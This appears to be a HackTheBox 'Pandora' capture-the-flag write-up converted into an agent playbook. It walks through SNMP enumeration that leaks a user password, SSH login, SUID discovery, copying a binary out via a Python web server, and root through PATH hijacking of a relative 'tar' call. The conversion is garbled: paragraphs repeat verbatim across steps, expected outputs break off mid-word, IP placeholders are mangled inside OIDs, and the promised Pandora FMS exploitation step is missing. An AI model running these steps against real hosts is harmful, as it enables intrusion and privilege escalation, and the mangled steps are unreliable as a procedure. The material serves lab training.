---
id: challenge-pandora-545637
name: Pandora
description: Welcome to my another writeup! In this HackTheBox Pandora machine, you'll learn: Enumerating SNMP, port forwarding, exploiting Pandora FMS, privilege escalation via exploiting PATH variable injection, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: web
triggers: [pandora, sql_injection, unknown]
tools: [nmap, gobuster, curl, wget, python, strings, file]
artifacts: [.txt, .conf, .log, .so]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-2b531e5ab1e8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Pandora

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-2b531e5ab1e8.json` (`TECH-AD098211E888BA11`)
**Source validation:** `imported`

## When to use

- Pandora
- sql_injection
- Unknown

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan and nmap! Rustscan: UDP port scan via nmap: (Rustscan doesn't support UDP port scan) Script scan on UDP port 161: According to rustscan and nmap result, we have 3 ports are opened:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|14:31:51(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|14:31:56(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 3072 24:c2:95:a5:c3:0b:3f:f3:17:3c:68:d7:af:2b:53:38 (RSA) | ssh-rsa AAAAB3Nza

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: Looks like it's a typical business website. Then, we can perform content discovery with tools like gobuster: Nothing weird...

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|14:32:17(HKT)]
└> echo "$RHOSTS pandora.htb" | sudo tee -a /etc/hosts
{target_ip} pandora.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|14:37:43(HKT)] └> gobuster dir -u http://pandora.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 40 [...] /assets (Status: 301) [Size: 311] [--> http://pandora.htb/assets/] /server-status (Status: 403) [Size: 276] [...] ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|14:39:48(HKT)] └> gobuster dir -u http://pandora.htb/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 40 [...

### 3. SNMP on UDP port 161

SNMP - Simple Network Management Protocol is a protocol used to monitor different devices in the network (like routers, switches, printers, IoTs...). To ensure that SNMP access works across manufacturers and with different client-server combinations, the Management Information Base (MIB) was created. MIB is an independent format for storing device information. A MIB is a text file in which all queryable SNMP objects of a device are listed in a standardized tree hierarchy. It contains at least on

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|15:03:01(HKT)] └> sudo nmap -p161 -sU --script snmp-brute $RHOSTS [...] PORT STATE SERVICE 161/udp open snmp | snmp-brute: |_ public - Valid credentials

### 4. Initial Foothold

Then, we can use that public string to enumerate the entire MIB. To do so, I'll use a tool called snmpwalk: In OID iso.{target_ip}.{target_ip}.1.5.1103, we found a credential for system user daniel!!!! Also, in the Rustscan's result, there's a SSH port is opened, which means we can SSH into user daniel! I'm user daniel!

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|15:15:54(HKT)] └> snmpwalk -c public -v1 $RHOSTS iso.{target_ip}.{target_ip} = STRING: "Linux pandora 5.4.0-91-generic #102-Ubuntu SMP Fri Nov 5 16:31:28 UTC 2021 x86_64" iso.{target_ip}.{target_ip} = OID: iso.{target_ip}.1.8072.3.2.10 iso.{target_ip}.{target_ip} = Timeticks: (267990) 0:44:39.90 iso.{target_ip}.{target_ip} = STRING: "Daniel" iso.{target_ip}.{target_ip} = STRING: "pandora" iso.{target_ip}.{target_ip} = STRING: "Mississipp

### 5. daniel to matt

Let's do some basic system enumerations! System users: System user daniel, matt SUID binaries: The /usr/bin/pandora_backup looks sussy: However, it's only executable by user root and group matt. So, we need to escalate our privilege to user matt first. Listening ports: Localhost port 3306 seems interesting, by default, MySQL uses port 3306. Enumerating webroot directory: In here, we saw there's 2 different webroot directories: html, pandora. html/: The html webroot directory is the web applicati

```bash
daniel@pandora:~$ find / -perm -4000 2>/dev/null
/usr/bin/sudo
/usr/bin/pkexec
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/umount
/usr/bin/pandora_backup
/usr/bin/passwd
/usr/bin/mount
/usr/bin/su
/usr/bin/at
/usr/bin/fusermount
/usr/bin/chsh
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
```

**Expected:** daniel@pandora:~$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash matt:x:1000:1000:matt:/home/matt:/bin/bash daniel:x:1001:1001::/home/daniel:/bin/bash daniel@pandora:~$ ls -lah /home total 16K drwxr-xr-x 4 root root 4.0K Dec 7 2021 . drwxr-xr-x 18 root root 4.0K Dec 7 2021 .. drwxr-xr-x 4 daniel daniel 4.0K Jul 26 07:18 daniel drwxr-xr-x 2 matt matt 4.0K Dec 7 2021 matt ... daniel@pandora:~$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Prog

### 6. daniel to matt (command 2)

Let's do some basic system enumerations! System users: System user daniel, matt SUID binaries: The /usr/bin/pandora_backup looks sussy: However, it's only executable by user root and group matt. So, we need to escalate our privilege to user matt first. Listening ports: Localhost port 3306 seems interesting, by default, MySQL uses port 3306. Enumerating webroot directory: In here, we saw there's 2 different webroot directories: html, pandora. html/: The html webroot directory is the web applicati

```bash
daniel@pandora:~$ file /usr/bin/pandora_backup
/usr/bin/pandora_backup: setuid regular file, no read permission
daniel@pandora:~$ ls -lah /usr/bin/pandora_backup
-rwsr-x--- 1 root matt 17K Dec  3  2021 /usr/bin/pandora_backup
```

**Expected:** daniel@pandora:~$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash matt:x:1000:1000:matt:/home/matt:/bin/bash daniel:x:1001:1001::/home/daniel:/bin/bash daniel@pandora:~$ ls -lah /home total 16K drwxr-xr-x 4 root root 4.0K Dec 7 2021 . drwxr-xr-x 18 root root 4.0K Dec 7 2021 .. drwxr-xr-x 4 daniel daniel 4.0K Jul 26 07:18 daniel drwxr-xr-x 2 matt matt 4.0K Dec 7 2021 matt ... daniel@pandora:~$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Prog

### 7. daniel to matt (command 3)

Let's do some basic system enumerations! System users: System user daniel, matt SUID binaries: The /usr/bin/pandora_backup looks sussy: However, it's only executable by user root and group matt. So, we need to escalate our privilege to user matt first. Listening ports: Localhost port 3306 seems interesting, by default, MySQL uses port 3306. Enumerating webroot directory: In here, we saw there's 2 different webroot directories: html, pandora. html/: The html webroot directory is the web applicati

```bash
daniel@pandora:~$ cat /etc/apache2/sites-available/pandora.conf

  ServerAdmin admin@panda.htb
  ServerName pandora.panda.htb
  DocumentRoot /var/www/pandora
  AssignUserID matt matt
  
    AllowOverride All
  
  ErrorLog /var/log/apache2/error.log
  CustomLog /var/log/apache2/access.log combined
```

**Expected:** daniel@pandora:~$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash matt:x:1000:1000:matt:/home/matt:/bin/bash daniel:x:1001:1001::/home/daniel:/bin/bash daniel@pandora:~$ ls -lah /home total 16K drwxr-xr-x 4 root root 4.0K Dec 7 2021 . drwxr-xr-x 18 root root 4.0K Dec 7 2021 .. drwxr-xr-x 4 daniel daniel 4.0K Jul 26 07:18 daniel drwxr-xr-x 2 matt matt 4.0K Dec 7 2021 matt ... daniel@pandora:~$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Prog

### 8. matt to root

During the enumerations process in user daniel, we found that there's a weird, non-default SUID binary: When this binary is running, it'll executed as the created user, which is root. We can try to run it: In the above message, we can see it's using tar binary to compress and backup the entire Pandora FMS webroot directory. But, let's transfer it and use strings to try to view what command is it using: As you can see, it's using tar with option -cvf to compress the Pandora FMS webroot directory

```bash
matt@pandora:~$ file /usr/bin/pandora_backup
/usr/bin/pandora_backup: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=7174c3b04737ad11254839c20c8dab66fce55af8, for GNU/Linux 3.2.0, not stripped
matt@pandora:~$ ls -lah /usr/bin/pandora_backup
-rwsr-x--- 1 root matt 17K Dec  3  2021 /usr/bin/pandora_backup
```

**Expected:** matt@pandora:~$ /usr/bin/pandora_backup PandoraFMS Backup Utility Now attempting to backup PandoraFMS client tar: Removing leading `/' from member names /var/www/pandora/pandora_console/AUTHORS tar: Removing leading `/' from hard link targets /var/www/pandora/pandora_console/COPYING [...] /var/www/pandora/pandora_console/ws.php Backup successful! Terminating program! ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|17:17:39(HKT)] └> wget http://$RHOSTS:9001/pandora_backup [...] ┌[s

### 9. matt to root (command 2)

During the enumerations process in user daniel, we found that there's a weird, non-default SUID binary: When this binary is running, it'll executed as the created user, which is root. We can try to run it: In the above message, we can see it's using tar binary to compress and backup the entire Pandora FMS webroot directory. But, let's transfer it and use strings to try to view what command is it using: As you can see, it's using tar with option -cvf to compress the Pandora FMS webroot directory

```bash
matt@pandora:~$ python3 -m http.server -d /usr/bin/ 9001
Serving HTTP on 0.0.0.0 port 9001 (http://0.0.0.0:9001/) ...
```

**Expected:** matt@pandora:~$ /usr/bin/pandora_backup PandoraFMS Backup Utility Now attempting to backup PandoraFMS client tar: Removing leading `/' from member names /var/www/pandora/pandora_console/AUTHORS tar: Removing leading `/' from hard link targets /var/www/pandora/pandora_console/COPYING [...] /var/www/pandora/pandora_console/ws.php Backup successful! Terminating program! ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|17:17:39(HKT)] └> wget http://$RHOSTS:9001/pandora_backup [...] ┌[s

### 10. matt to root (command 3)

During the enumerations process in user daniel, we found that there's a weird, non-default SUID binary: When this binary is running, it'll executed as the created user, which is root. We can try to run it: In the above message, we can see it's using tar binary to compress and backup the entire Pandora FMS webroot directory. But, let's transfer it and use strings to try to view what command is it using: As you can see, it's using tar with option -cvf to compress the Pandora FMS webroot directory

```bash
matt@pandora:~$ export PATH=/tmp:$PATH
matt@pandora:~$ echo $PATH
/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
```

**Expected:** matt@pandora:~$ /usr/bin/pandora_backup PandoraFMS Backup Utility Now attempting to backup PandoraFMS client tar: Removing leading `/' from member names /var/www/pandora/pandora_console/AUTHORS tar: Removing leading `/' from hard link targets /var/www/pandora/pandora_console/COPYING [...] /var/www/pandora/pandora_console/ws.php Backup successful! Terminating program! ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Pandora)-[2023.07.26|17:17:39(HKT)] └> wget http://$RHOSTS:9001/pandora_backup [...] ┌[s

### 11. Rooted

root.txt:

**Expected:** root_bash-5.0# cat /root/root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `LSB`, `SYSV`, `GNU`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
